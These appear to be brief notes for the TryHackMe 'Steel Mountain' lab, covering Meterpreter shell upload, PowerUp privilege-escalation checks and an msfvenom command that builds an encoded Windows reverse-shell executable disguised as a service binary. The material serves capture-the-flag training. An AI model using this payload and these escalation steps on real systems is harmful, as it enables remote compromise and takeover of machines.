# With Metasploit

* https://blog.razrsec.uk/steel-mountain-walkthrough/
* https://medium.com/@ratiros01/tryhackme-steel-mountain-2ab2353cb302

```
upload shell_path/shell_name
load powershell
powershell_shell
. .\PowerUp.ps1
Invoke-AllChecks
```

`msfvenom -p windows/shell_reverse_tcp LHOST=10.10.22.145 LPORT=4443 -e x86/shikata_ga_nai -f exe -o ASCService.exe`



# Without Metasploit





# Others
Shikata Ga Nai
https://security.stackexchange.com/questions/130256/what-is-shikata-ga-nai

Netcat
https://www.varonis.com/blog/netcat-commands/